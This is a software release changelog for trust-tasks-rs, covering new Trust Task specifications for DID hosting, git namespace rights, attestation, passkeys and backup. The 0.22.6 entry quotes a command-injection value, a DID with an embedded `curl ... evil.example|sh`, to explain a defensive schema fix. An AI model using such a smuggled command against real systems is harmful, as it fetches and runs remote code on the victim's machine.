* feat(vta): Trust Tasks for the VTA's REST-only health, session-revocation and wrapping-key routes

  Three Verifiable Trust Agent routes were reachable only over REST. Each
  gets a Trust Task, so an agent serves it identically over TSP, DIDComm
  and HTTPS.

  - vta/health/details/0.1 replaces GET /health/details: version,
    mediator, seal and at-rest encryption state, TEE status, TSP
    advertisement, and the restore the agent's state derives from.
    Public, anonymous, request proof OPTIONAL and response proof
    REQUIRED, like vta/attestation/status/0.1.
  - auth/revoke-session/0.2 replaces DELETE /auth/sessions?did=: adds a
    `subject` form ending every session of a subject the producer could
    withdraw the access of (a scoped administrator cannot reach an
    unrestricted one), answers a refusal with permissionDenied, and drops
    0.1's `notOwner`, which contradicted 0.1's own non-disclosure rule.
    Backwards-compatible: every 0.1 payload is a valid 0.2 payload.
  - keys/import-wrapping-key/0.1 replaces GET /keys/import/wrapping-key:
    a fresh, single-use, minutes-long key a producer seals a private key
    to for keys/import's privateKeySealed carrier over a transport that
    is not end to end. Returned as an Ed25519 did:key; the response proof
    is REQUIRED because the TLS terminator the task routes around could
    otherwise substitute its own key.

  Rust, TypeScript, Go and Dart bindings regenerated.



## [0.23.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.23.4...trust-tasks-rs-v0.23.5) — 2026-09-27


### Added

- **did-management**: Trust Tasks for the DID hosting service's REST-only surface ([#661](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/661))

* feat(did-management): Trust Tasks for the DID hosting service's REST-only surface

  Specs for every remote surface of affinidi-webvh-service that had none, so each can move onto the service's central Trust Task dispatch over TSP, DIDComm and HTTPS:

  - did-management: did/log, agent-name/resolve, domain/list, registry/list|get|check|purge-domain, stats/get|timeseries, server/config|info, identity/list|retire, and _shared/0.2 service-instance.
  - did-management/replica/domain: upsert, assign, unassign, purge (the control plane to edge hop, today sent on the admin URIs or unspecified).
  - webvh: sync/update 0.2 and sync/delete 0.2 (proof required, a disabled member, watchers as replicas), sync/batch 0.1, witness/sign and witness/key/create|list|delete.
  - auth: step-up/start (replaces the bespoke REST start/finish paths), and passkey/enroll/invite/list|update|revoke addressed by inviteId, never by token.

  Every task requires a proof except the public did-management/server/info read. Bindings regenerated for Rust, TypeScript, Go and Dart.



## [0.23.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.23.3...trust-tasks-rs-v0.23.4) — 2026-09-27


### Added

- **git-ns**: Administrator reads — view 0.5, namespace/list and repo/list ([#659](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/659))

* feat(git-ns): administrator reads — view 0.5, namespace/list and repo/list

  Three signed read tasks replace the bearer-authenticated administrator
  views VTCs served beside git-ns/view:

  - git-ns/view/0.5 adds scope: administrator (everything in the
    namespaces the caller administers, reasons included) and
    breakGlass: true (narrow to break-glass records). The response is
    0.4's.
  - git-ns/namespace/list/0.1 lists administered namespaces with admins,
    repository count, bridge, role map and forge status.
  - git-ns/repo/list/0.1 lists repositories in administered namespaces
    with owners, right counts, bootstrap, sync and the bridge's report.

  Proof REQUIRED on all three; no side effects. Authority is the
  community-administrator capability (every namespace) or a live explicit
  git.ns.admin (that namespace); each declares notAdministrator, answered
  alike for an unknown namespace and one the caller does not administer.

- **auth/passkey**: An administrator lists one member's passkeys (admin-list 0.1) ([#658](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/658))

auth/passkey/list lists only the signer's own credentials and refuses a
  subject in the payload, so no task let an administrator see which step-up
  passkeys a member holds — and so which credentialId to hand to
  auth/passkey/revoke/start 0.2.

  auth/passkey/admin-list 0.1:

  - Proof REQUIRED: the administrator is the issuer. The subject and a purpose
    (session | stepUp, no default) are named in the payload, and are a request,
    never a grant: the consumer authorises the administrator over that subject
    from its own state.
  - Refusals, in order: notAdministrator (before the subject is looked at);
    subjectUnknown, also for a subject outside the administrator's authority,
    so the code is no oracle; purposeNotSupported; subjectNotMember.
  - The response is { subject, purpose, credentials }, each a ListedCredential
    of credentialId, deviceLabel, registeredAt, lastUsedAt and signCount — no
    key material, no public key, no attestation, additionalProperties false.
    The counter is disclosed to the administrator, as the operator who acts on
    a cloning signal.
  - sideEffects none: listing touches no counter and no last-used time.
  - Privacy: only administrators with authority over the subject; the family
    audits writes, not reads, and a consumer that audits administrative reads
    SHOULD include this one.

  Rust, TypeScript, Go and Dart bindings regenerated.



## [0.23.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.23.2...trust-tasks-rs-v0.23.3) — 2026-09-26


### Added

- **vta/services**: Report, and update 1.1 with a mediator drain window ([#656](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/656))

* feat(vta/services): report, and update 1.1 with a DIDComm drain window

  Two gaps that keep the VTA's service management on bespoke REST routes, found
  moving the SDK onto the Trust Task spine.

  - `vta/services/report/0.1` — per-mediator inbound counts and each sender's
    last-seen mediator over a window, so an operator can tell who is still on the
    old route before ending a drain. Today it exists only as a bearer-token REST
    route (`GET /mediators/report`). Operator-only, with a REQUIRED request proof:
    the response is a contact log of other parties' DIDs, which the recipient may
    release only to a signer it has decided is the agent's operator.
  - `vta/services/update/1.1` — adds an optional `drainTtlSecs` for `didcomm`.
    Replacing the mediator drains the old one, and 1.0 gave the operator no say in
    how long, so the agent could only apply its default. The REST route and the
    CLI (`services didcomm update --drain-ttl`) carry an operator-chosen window;
    without it here, moving the CLI to the Trust Task would silently drop the
    option. A 1.0 request is a valid 1.1 request; a value below the recipient's
    floor may be raised to it, and must be over a DIDComm-carried request.

  (`services/report` was pushed to #654 after it merged, so it did not ship there.)

  Rust, TypeScript, Go and Dart bindings regenerated; `npm run build` (strict
  Security & Privacy), `check-bindings` and the Rust tests (903) pass.



## [0.23.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.23.1...trust-tasks-rs-v0.23.2) — 2026-09-26


### Added

- **vta/attestation**: Status, report and config-report as Trust Tasks ([#654](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/654))

A VTA running in a TEE answers three attestation reads today only as
  unauthenticated REST routes (`GET /attestation/status`, `POST`/`GET
  /attestation/report`, `POST /attestation/config-report`), and a DIDComm
  protocol arm nothing sends to. Specifying them lets the agent serve them on its
  Trust Task spine over TSP, DIDComm and HTTPS alike, and retire both.

  - `vta/attestation/status/0.1` — which TEE the agent detected at boot. A claim,
    not evidence; it tells the verifier what to ask for.
  - `vta/attestation/report/0.1` — fresh evidence binding a verifier-chosen
    32-byte nonce and the agent's DID. The nonce is REQUIRED: there is no
    nonce-less (cached) form, because a report nobody asked for is one anybody can
    replay.
  - `vta/attestation/config-report/0.1` — fresh evidence binding the nonce and
    the SHA-384 of the canonical, secret-free view of the configuration the
    enclave booted, so a tenant can check operator-supplied settings (its KMS key)
    before onboarding.

  All three: request proof OPTIONAL (a verifier asks before it trusts the agent,
  often with no key the agent knows, and the nonce is what makes an answer its
  own), response proof REQUIRED (the agent's `authentication` signature ties its
  DID to the evidence it returns), no side effects, transient retention. Each
  spec states the verifier's checks — vendor root, measured image, the nonce
  inside the evidence, and the DID the evidence binds against the document's
  issuer.

  Rust, TypeScript, Go and Dart bindings regenerated; `npm run build`,
  `check-bindings` and the Rust tests pass.



## [0.23.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.23.0...trust-tasks-rs-v0.23.1) — 2026-09-26


### Fixed

- **git-ns/view**: 0.4 requires a proof, as 0.1–0.3 do ([#652](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/652))

#642 made `proof` REQUIRED on git-ns/view 0.1, 0.2 and 0.3, because the
  VTC answers the caller about their own namespaces, rights and linked
  accounts and must know from the document itself who the caller is.
  View 0.4 ([#641](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/641)) was written against the earlier text and landed after,
  still declaring `proof` RECOMMENDED with the old transport-integrity
  rationale.

  View 0.4 now declares `proof` REQUIRED with 0.3's rationale. Nothing
  else in the specification discussed the proof. Bindings regenerated for
  Rust, TypeScript, Go and Dart: `IS_PROOF_REQUIRED` is true for v0_4.

  No other version added by #635–#651 declares a weaker proof
  requirement than its predecessor.



## [0.23.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.22.7...trust-tasks-rs-v0.23.0) — 2026-09-26


### Added

- **git-ns**: Separation of duties for elevated rights, with an audited break-glass ([#641](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/641))

* feat(git-ns): separation of duties for elevated rights, with an audited break-glass

  An elevated git right (git.ns.admin, git.repo.create, git.repo.own) is now
  always granted by someone other than its recipient, and the one way to give
  oneself one is an explicit, justified, highly visible break-glass that another
  administrator ratifies or revokes.

  - git-ns/right/grant 0.3: fixed rule 7, separation of duties, refused with
    git-ns:selfGrantNotAllowed. It binds every task that records a right on the
    actor's own authority (drift/resolve adopt, repo/adopt, namespace/reseat);
    bind and repo/create are not self-grants. Rules 3 and 4 count only records
    with no expiry that are not unratified break-glass.
  - git-ns/right/break-glass 0.1 (new): self-grant of an elevated right the
    actor may already grant, or git.ns.admin on a headless namespace for a
    community administrator. Mandatory justification, destructive, immediate,
    no expiry, highest-severity audit, notice to every administrator, visible
    until ratified or revoked. Policy may disable, delay or tighten it, never
    quieten it.
  - git-ns/right/ratify 0.1 (new): another administrator clears the flag,
    bound to the breakGlass.at they read.
  - git-ns/right/break-glass-notice 0.1 (new): the VTC's signed push to every
    community administrator and namespace admin, for break-glass, ratified and
    revoked.
  - git-ns/right/revoke 0.3: any community administrator may revoke an
    unratified break-glass record; policy cannot refuse that.
  - git-ns/view 0.4: unratified break-glass records go to every administrator
    they concern, whatever else the caller may see.
  - git-ns/_shared 0.4: BreakGlass, RightRecord.breakGlass, ElevatedRight.

  Rust, TypeScript, Go and Dart bindings regenerated.

- **git-ns**: Drift/resolve 0.3 binds an adoption to the member it names ([#640](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/640))

* feat(git-ns): drift/resolve 0.3 binds an adoption to the member it names

  A drift/resolve 0.2 adoption did not name who receives the right. The VTC
  resolved the item's forge account to whoever had linked it when the task
  ran, so an account unlinked and linked again, to someone else, between the
  resolver reading the item and signing granted a right, published to the
  Trust Registry, to a member the resolver never saw. The signed document
  said nothing otherwise: observed bounded which role an adoption records,
  nothing bounded to whom.

  drift/resolve 0.3 adds `subject`, the DID of the member the resolver read
  as linked to the account. It is required for adopt and absent for revert,
  refused as malformedRequest otherwise (as a missing `observed` is, and
  likewise stated in prose rather than a schema conditional). The VTC adopts
  only while the account is still linked to exactly that member, re-checked
  under the same exclusion as the write that records the right, and refuses
  otherwise with the new git-ns/drift/resolve:subjectChanged.

  Versioning. A 0.2 document is a 0.3 document with no `subject`: still a
  valid revert, now a malformed adopt. Required-for-one-action is not
  backwards-compatible, so this is a MINOR increment under the draft
  allowance of SPEC 5.2. A VTC serving older versions SHOULD NOT accept a
  0.1 or 0.2 adopt, since it cannot know whom that resolver meant, and SHOULD
  refuse one naming 0.3.

  git-ns/view still returns a member only their own account links, so a
  client that has only git-ns/view cannot adopt another member's role; the
  spec says so. Invalid examples cover a DID URL, shell metacharacters and a
  list as `subject`.

  Bindings regenerated for Rust, TypeScript, Go and Dart.

- **git-ns**: Re-project roles on demand, and the bridge reports its role map ([#639](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/639))

* feat(git-ns): re-project roles on demand, and the bridge reports its role map

  A bridge's role map (which forge role own, maintain and commit.sign get)
  is the community's to configure per bridge, forge, namespace and
  repository, but nothing told the VTC what map was in force, and a
  change reached a repository only at its next unrelated projection.

  - git-ns/bridge/event 0.3: a new event type, roleMapReported. The bridge
    reports, per namespace, its role map as the forge applies it (rounded
    onto the forge's ladder: `none` < `read` < `triage` < `write` <
    `maintain` < `admin`), each repository whose map differs (`repos`), and
    each repository whose roles it last projected under a different map
    (`stale`). Sent at start-up, on a map change and after bindCompleted.
    The map has no member for git.ns.admin: a namespace admin projects to
    no forge role whatever the configuration. The VTC refuses an unordered
    map, confines `repos` and `stale` to the namespace, uses the map
    wherever it shows or derives a forge role, and SHOULD re-project each
    stale repository. Everything else is restated unchanged from 0.2; the
    schema pins _shared/0.3, wire-identical for every event shape.

  - git-ns/roles/reproject 0.1 (new): a community administrator, or a
    namespace admin by explicit record, has the VTC send the complete
    desiredRoles of one repository, or of every active or orphaned
    repository in a namespace, again. No right changes and nothing is
    published; the audit record says who asked and why. Refused in manual
    mode (manualMode) and while the bridge has no access (noForgeAccess).

  - git-ns/drift/resolve 0.2 (draft, in place): the projected right of a
    role is the lowest right whose role in the bridge's reported map is
    that role; the default map without a report.

  Bindings regenerated for Rust, TypeScript, Go and Dart.

- **vta/webvh/dids/keys**: Named key roles and per-role rotation for a VTA's DIDs ([#638](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/638))

* feat(vta/webvh/dids/keys): named key roles and per-role rotation for a VTA's DIDs

  Adds the Trust Tasks every client uses to manage the key roles of the
  did:webvh identities a VTA holds keys for (its own, and those of the
  VTCs and VTNs provisioned on it), aligned with the VTI key-roles draft
  (dtgwg-vti-spec#42): attestation, operational, messaging and update.

- **git-ns/account/unlink**: A member unlinks their own forge account ([#636](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/636))

* feat(git-ns/account/unlink): a member unlinks their own forge account

  git-ns/account/link said a binding lasts "until the member unlinks or
  leaves", but no task unlinked: the only way to drop an account was to
  link another on the same forge, or to leave the community.

- **git-ns**: Bridge/job 0.4 and namespace/reseat 0.3, a namespace admin gets no forge role ([#635](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/635))

* feat(git-ns): bridge/job 0.4 and namespace/reseat 0.3 — a namespace admin gets no forge role

  A namespace admin exercises git.ns.admin through the VTC and its bridge,
  never through a forge role: the bridge does not make them an owner of the
  organisation and gives them no role on any repository for it.

  git-ns/bridge/job 0.4:
  - desiredRoles carries, per person, the highest right recorded in their
    own name on the repository (own, maintain or commit.sign there, or
    commit.sign on the namespace), never one held only because git.ns.admin
    implies it. A namespace admin with none is listed at git.ns.admin, which
    every adapter maps to no role, so the bridge takes off a role it manages
    that they still hold. An admin who is also a recorded owner is listed as
    the owner.
  - Each forge account appears in desiredRoles at most once.
  - repo is required for projectRoles: the namespace-level job, which only
    ever projected git.ns.admin as organisation owners, no longer exists.
  - removeAccounts may name an account listed at git.ns.admin.
  - A VTC must not send 0.4 to a bridge that has not shown it takes 0.4, and
    should read an unsupportedType or unsupportedVersion refusal as the
    bridge taking only earlier versions.

  git-ns/namespace/reseat 0.3: step 8 no longer queues a namespace-level
  forge projection. Wire-identical to 0.2.

  Earlier versions are unchanged. Both are draft, so the breaking changes
  ship as MINOR increments under the draft allowance of SPEC 5.2.



### Security

- **didcomm**: A consumer may require a proof over DIDComm ([#642](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/642))

The DIDComm binding lets a producer omit `proof` because the envelope
  authenticates the sender. A consumer that authorizes on the sender's identity
  now MAY decline that allowance and require an in-band proof on every document
  it accepts over the binding, rejecting a document without one as
  `proofRequired` and one whose proof does not identify the transport sender as
  `identityMismatch`. A producer SHOULD include a proof on every document it
  sends over DIDComm so it is accepted either way.

  The tasks whose consumer authorizes or answers on the caller's identity alone
  now declare `proof` REQUIRED, so the identity rests on the document on every
  transport:

  - vtc/vetting/vetters/profile/0.1
  - vtc/vetting/vetters/resend/0.1
  - vtc/members/personhood/challenge/0.1
  - git-ns/view/0.1, 0.2 and 0.3
  - git-ns/account/link-status/0.1

  All are drafts, edited in place. Bindings regenerated for Rust, TS, Go and
  Dart.

- **proof**: Check a proof's verificationMethod against its proofPurpose ([#637](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/637))

* security(proof)!: check a proof's verificationMethod against its proofPurpose

  The stock Verifier accepted a proof signed by any key listed under the
  issuer's authentication or assertionMethod, whatever proofPurpose the proof
  declared. It did not check that the verification method's controller was the
  issuer. W3C Data Integrity requires both, through Controlled Identifiers
  v1.0 §3.3.

  - New ProofPurpose type (assertionMethod, authentication,
    capabilityInvocation, capabilityDelegation). Parsing refuses keyAgreement
    and unknown values.
  - New ProofPurposeResolver trait resolves a verificationMethod for one
    purpose. CachedDidResolver implements it. It requires the resolved
    document's id and the method's controller to be the DID that names the
    method. It requires the method to be listed under the relationship the
    purpose names, by absolute DID URL, by a fragment relative to the
    document id, or embedded. DidKeyResolver implements it with did:key's
    implicit relationships: the key named `did:key:<id>#<id>` signs for all
    four purposes, and an X25519 did:key signs for none.
  - Verifier resolves through a ProofPurposeResolver, so every proof is
    checked against its own purpose.
  - New PurposeBound wraps a ProofPurposeResolver as an upstream
    VerificationMethodResolver bound to one proof's purpose. It is for
    callers of DataIntegrityProof::verify.
  - sign_trust_task and ProofExt::sign default to proofPurpose authentication.
    They refuse a purpose that names no signing relationship.
  - Resolver errors name the rule that failed. They carry no DID, document or
    key material.



### Specifications

- **device**: Register the keyExport capability ([#643](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/643))

keys/export-secret/0.1 authorizes against "standing over the key's
  scope" and leaves the grant's shape to the implementation. Where it is a
  device capability there should be a registered value, as there is for
  roomPresent and roomOpen, so implementations do not each carry a private
  one. The VTA already gates export on it.

  keyExport (key-export in the 0.1 casing) is deliberately separate from
  sign: a producer that may ask the custodian to use a key loses that the
  moment its entitlement changes, while a producer that took the key keeps
  it after its authority is withdrawn. export-secret now names the value
  and says a sign grant is not a keyExport grant. The value is additive,
  so a consumer that does not recognise it ignores it.

  Bindings regenerated (Rust, TS, Go, Dart); no version bumps.



## [0.22.7](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.22.6...trust-tasks-rs-v0.22.7) — 2026-09-24


### Added

- **backup**: A node-neutral backup and restore family ([#633](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/633))

`vta/backup/*` is the agent's descriptor-based backup and restore: a slot,
  digests pre-committed before any byte moves, the bundle carried either as an
  HTTPS stream or chunk by chunk over the agent's own Trust Task transport, and a
  finalize step that previews before it replaces. Nothing in that transfer is
  specific to an agent, and a community node needs exactly the same thing for the
  same reason: a backup of any real node is too large for one document, and a
  node that bounds a document's size before checking its proof — as it must on a
  binding that authenticates no sender — cannot accept one that way.
  `vtc/backup/import/0.1`, which carries the whole envelope inline, is the case
  in point.

  This adds `backup/{initiate-export, get-chunk, complete-export,
  initiate-import, put-chunk, finalize-import, abort}/0.1`, derived from the
  latest `vta/backup/*` versions and made node-neutral:

  - The parties, prose and error-code slugs name a node rather than an agent.
  - What a backup contains is the node's to define. `finalize-import`'s
    response replaces the agent-specific `keyCount` / `aclCount` /
    `contextCount` / `auditCount` / `importedSecretCount` with one `counts` map
    keyed by the node's own record kinds — an agent's `keys`, `acl`, `contexts`,
    `audit`, `importedSecrets`; a community's backed-up keyspaces — still
    counts, never contents.
  - The transfer shapes (descriptor, chunk manifest, chunk data, bundle id) are
    referenced from `vta/_shared/0.1/backup-transfer` rather than copied. A copy
    with the node-neutral wording would have been a second definition that the
    TypeScript generator disambiguates by renaming the published `ChunkData`,
    `ChunkSize`, `ChunkManifest`, `ChunkedDescriptor` and `BundleDescriptor`
    exports — a break for every TS consumer, for no difference on the wire.
  - The "Changes from 1.0" history sections are dropped; a new 0.1 has no
    predecessor, and the abstract says where the family came from.

  `vta/backup/*` stays served while agents adopt this family, and
  `vtc/backup/{export,import}` remain for a node small enough to fit one
  document. Retiring the agent-specific versions is a later change.

  Bindings regenerated for Rust, TypeScript, Go and Dart; the only change to
  existing generated code is the new `backup` feature and index entries.



### Specifications

- **auth/step-up**: A step-up bound to one operation needs no session ([#631](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/631))

`approve-response/0.3` introduced the bound approval — one that authorizes a
  single operation and elevates nothing, answered `recorded` — but
  `approve-request` still required a `sessionId`, and `approve-response` echoed
  one. So the only operations a step-up could be bound to were ones that arrived
  over a session.

  An operation that arrives as a signed Trust Task document has none: its
  authority is its proof. Binding the human's gesture to one of their sessions
  after the fact cannot say which, and a window opened on any of them is one a
  process holding the signer's key can spend on acts the human never saw — the
  same defect as a session elevation standing in for consent.

  - `approve-request/0.3`: `sessionId` is omitted for a step-up bound to an
    operation that arrived without a session, and a relying party MUST NOT fill
    it with a session it chose after the fact. A new `boundTo` names the bound
    operation — for a signed document, a digest of its type and payload salted
    with the challenge, since an unsalted digest over a short, predictable
    payload is a confirmation oracle. A new "Inline delivery" section lets a
    relying party with no push channel carry the request in the refusal of the
    operation it is for (`details.stepUpRequest`); it is authenticated by being
    the relying party's own reply, so a producer must not surface one received
    any other way, and it is for bound step-ups only. The four Security &
    Privacy sub-headings are added.
  - `approve-response/0.4`: `sessionId` is echoed exactly when the request
    carried one, and a response carrying one for a session-less step-up is
    refused (`subjectMismatch`), so a bound approval cannot be read as naming a
    session to elevate. The subject is compared with the subject bound to the
    pending step-up rather than with a session's.

  Both are backward-compatible minors: a required member became optional and an
  optional one was added. Motivated by the community node's signed-document
  step-up (OpenVTC/verifiable-trust-infrastructure#1713) and by
  trustoverip/dtgwg-vti-spec#40, which amends VTI-APV-003 to admit it.

  Bindings regenerated for Rust, TypeScript, Go and Dart.



## [0.22.6](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.22.5...trust-tasks-rs-v0.22.6) — 2026-09-24


### Added

- **git-ns**: Hold every DID to the W3C DID Core syntax ([#629](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/629))

The family's shared `Did` pattern, `^did:[a-z0-9]+:\S+$`, accepted
  anything without whitespace after the method: shell metacharacters,
  quotes, backticks, `/`, `?` and `#`. A security review found that
  `did:web:x.example$(curl${IFS}-s${IFS}evil.example|sh)` validated as a
  right's subject and later reached a copyable shell command in an admin
  UI.

  git-ns/_shared 0.3 narrows `Did` to a bare DID per DID Core 3.1:
  `did:`, a lowercase method name, and a method-specific id of
  colon-separated segments of `A-Z a-z 0-9 . - _` and percent-encoded
  octets, the last one non-empty. No path, query or fragment: every
  member typed `Did` names a party (subjects, owners, grantedBy, a
  transfer's `to`, a job's subjects), never a verification method. No
  other definition changes, and no DID-URL field in the family uses
  `Did`. The framework defines no DID pattern to reuse; issuer and
  recipient are unconstrained VIDs.

  Versioning. SPEC 6.6 item 1 requires a narrowed constraint in a shared
  schema component to be a new component version, so _shared/0.1 and
  0.2 are untouched. Item 3 couples adoption to a new version of each
  consuming specification, and the in-place rule of 5.2 covers only
  re-pins with no wire effect, so each latest spec version that carries
  a `Did` gets a new version. They are all draft, so the breaking
  narrowing ships as a MINOR increment under the draft allowance of 5.2:

    view 0.3, bridge/job 0.3, drift/resolve 0.2, namespace/reseat 0.2,
    repo/adopt 0.2, repo/archive 0.2, repo/create 0.2,
    repo/transfer 0.2, right/grant 0.2, right/revoke 0.2

  Each restates its predecessor with a "Changes from" section, pins
  _shared/0.3, and links to the newest versions of its siblings. The
  specs that carry no `Did` (account/*, bridge/event, bridge/result,
  namespace/bind, namespace/unbind) are unchanged.

  The six specs with a `Did` in the request gain invalid examples: shell
  metacharacters, whitespace, a `#` fragment and an uppercase method
  (and, for bridge/job, a bad `desiredRoles[].subject`).

  Bindings regenerated for Rust, TypeScript, Go and Dart. In TypeScript
  the hoisted `SharedComponents.Did`, `RepoSummary` and `RightRecord` now
  exist in two shapes and take family/version-qualified names
  (`Did_GitNsV0_1`, `Did_GitNsV0_3`, ...), as in #508; each spec module
  still exports them under their own names.



## [0.22.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.22.4...trust-tasks-rs-v0.22.5) — 2026-09-24


### Added

- **git-ns/bridge/event**: Detach on transfer and name reuse, confine events to their namespace ([#627](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/627))

git-ns/bridge/event 0.2. The wire format is unchanged. What the VTC does
  with three kinds of event changes:

  - repoTransferred always detaches the repository and withdraws its
    rights, wherever `to` is -- another owner, another forge, or another
    namespace, even one the same VTC governs. Rights never move. 0.1
    handled a transfer into a bound namespace as a rename, which let a
    forge-side act hand the receiving namespace's admins owners and
    committers they never chose. The receiving namespace sees the
    repository as repoCreatedUnmanaged, and its admins adopt it and grant
    afresh. Renames within the namespace are unchanged.
  - repoCreatedUnmanaged at a governed name whose forge id differs from
    the recorded one detaches the old repository first (name reuse), so
    the newcomer inherits nothing.
  - Every resource an event names (resource, from, a rename's to, drift
    items) must lie inside the event's namespace, else permissionDenied.
    The one exception is a transfer's `to`: it says where the repository
    went, and nothing is done there.

  drift/resolve 0.1 and bridge/job 0.2 now link to event 0.2. Bindings
  regenerated for Rust, TypeScript, Go and Dart.



## [0.22.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.22.3...trust-tasks-rs-v0.22.4) — 2026-09-24


### Added

- **git-ns**: Drift resolution, namespace reseat, linked accounts in view ([#625](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/625))

Three follow-ups to the git-ns family. Released versions are untouched;
  every change is a new version folder or a new task.

  - git-ns/view 0.2: the response also carries `accounts`, the forge
    accounts linked to the caller's own DID (ForgeAccount + linkedAt),
    never another member's; narrowed to the resource's forge when
    `resource` is given. Required, empty when none. Everything else is
    restated unchanged from 0.1.

  - git-ns/drift/resolve 0.1 (new): an owner of a repository, explicit or
    implied (so namespace admins too), resolves one reported drift item.
    Drift items have no stable id -- they are recomputed and replaced
    wholesale by every bridge event -- so the item is selected by type,
    plus the account for the three role types (at most one role item per
    account per repository), plus an `observed` guard, required for adopt.
    `adopt` records the right the observed role projects to, evaluated
    exactly as git-ns/right/grant (fixed rules, policy, idempotence);
    refused with accountNotLinked when the account has no member, and
    notAdoptable / noMatchingRight where no right fits. `revert` sends the
    bridge the job that restores the projection.

  - git-ns/bridge/job 0.2: projectRoles gains `removeAccounts`. 0.1 only
    converges roles the bridge manages and reports other roles as drift
    without removing them, so it cannot revert a collaborator added on
    the forge. The rest of the revert table reuses 0.1 jobs.

  - git-ns/namespace/reseat 0.1 (new): a community administrator grants
    git.ns.admin on a headless namespace (no live, unexpired, member-held
    git.ns.admin record) to a current member, with a required audit
    statement. Destructive class; refused with notHeadless otherwise. It
    also states that expiring git.ns.admin records do not count toward
    the last-admin invariant. That rule lives here and is not a new
    right/grant version: 0.1 says nothing about expiring records, so no
    valid document changes meaning.

  - git-ns/_shared 0.2: adds DriftType, the value set a drift selector
    shares with DriftItem.type. DriftItem keeps its inline list so it is
    textually identical to 0.1. That keeps the TypeScript component
    hoisting additive: renaming SharedComponents.DriftItem would have
    been a break.

  The spec forbids declaring consent classes (SPEC 7.3 item 13), so the
  "elevated" impact of reverting an owner-level role is written as a
  consequence and as descriptive impact prose in drift/resolve.

  Bindings regenerated for Rust, TypeScript, Go and Dart.



## [0.22.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.22.2...trust-tasks-rs-v0.22.3) — 2026-09-23


### Added

- **git-ns**: Add the git namespaces specification family ([#621](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/621))

* feat(git-ns): add the git namespaces specification family

  A VTC can say today that a DID may sign commits for an org or a repo, and
  nothing else about git: who owns a repository, who may create one, who may
  merge and who may grant commit rights all live on the forge, and drift from
  the VTC as soon as someone clicks a button. git-ns makes the VTC the source of
  truth for all of it. Rights are per resource, not per role; the Trust Registry
  is the published projection verifiers read, and the forge is the enforced one.

  Five rights, spelled as the TRQP actions the VTC publishes them under:
  git.ns.admin, git.repo.create, git.repo.own, git.repo.maintain and
  git.commit.sign. Resources are forge-qualified and lowercase
  (github.com/acme/widgets, codeberg.org/acme), so a right never crosses forges
  and a community can host where it likes.

  Member- and admin-facing tasks, addressed to the VTC:

  - git-ns/namespace/bind, git-ns/namespace/unbind
  - git-ns/repo/create, git-ns/repo/adopt, git-ns/repo/transfer,
    git-ns/repo/archive
  - git-ns/right/grant, git-ns/right/revoke
  - git-ns/view
  - git-ns/account/link, git-ns/account/link-status

  git-ns/right/grant carries the family's rights model: implied rights, the
  grant-authority table, and six fixed rules a VTC enforces in its own code
  before policy runs, which policy can narrow and never loosen: scope
  containment, no escalation, the last-owner invariant, a last-admin invariant,
  the members-only floor for namespace rights, and policy-may-only-narrow. Each
  refusal has its own error code, declared once at the family level (git-ns:*).

  VTC <-> bridge tasks, for the per-community service that holds the forge
  credentials and the forge adapters:

  - git-ns/bridge/job — seven convergent, forge-neutral job kinds
  - git-ns/bridge/result — exactly one per job, per-step outcomes
  - git-ns/bridge/event — nine forge-neutral event types plus drift

  Shared shapes (resources, namespaces, RepoSummary, RightRecord, drift) live in
  git-ns/_shared/0.1.

  Bindings regenerated for Rust, TypeScript, Go and Dart; conformance checks
  agree. trust-tasks-rs gains a git-ns feature, in all-specs.



## [0.22.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.22.1...trust-tasks-rs-v0.22.2) — 2026-09-23


### Added

- **vtc/vetting/vetters/event-mode**: The exception to the constant drip ([#620](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/620))

A vetter's ordinary rate is a few tokens a tick, whether or not they have
  vetted anyone. That is the right rate for ordinary weeks and the wrong one for
  a conference desk, and the answer is deliberately not a bigger drip under the
  same key: it is a separate token label for a named event, with its own rate,
  its own expiry, and a group of vetters large enough that a spend under it still
  hides one.

  This task carries the vetter's half of that, which is only ever a request. The
  approval is an act by someone else, through the community's own administrative
  surface, and the specification says why there is no Trust Task for it: a task
  the vetter could send is a task a vetter could be made to send.

  The response says where the request stands, and carries a group *count* rather
  than a group. Who else is at the event is the anonymity set, so the number is
  the most a member may be told — enough to tell "nobody has approved it" from
  "not enough people have asked", which are the two reasons a request waits.

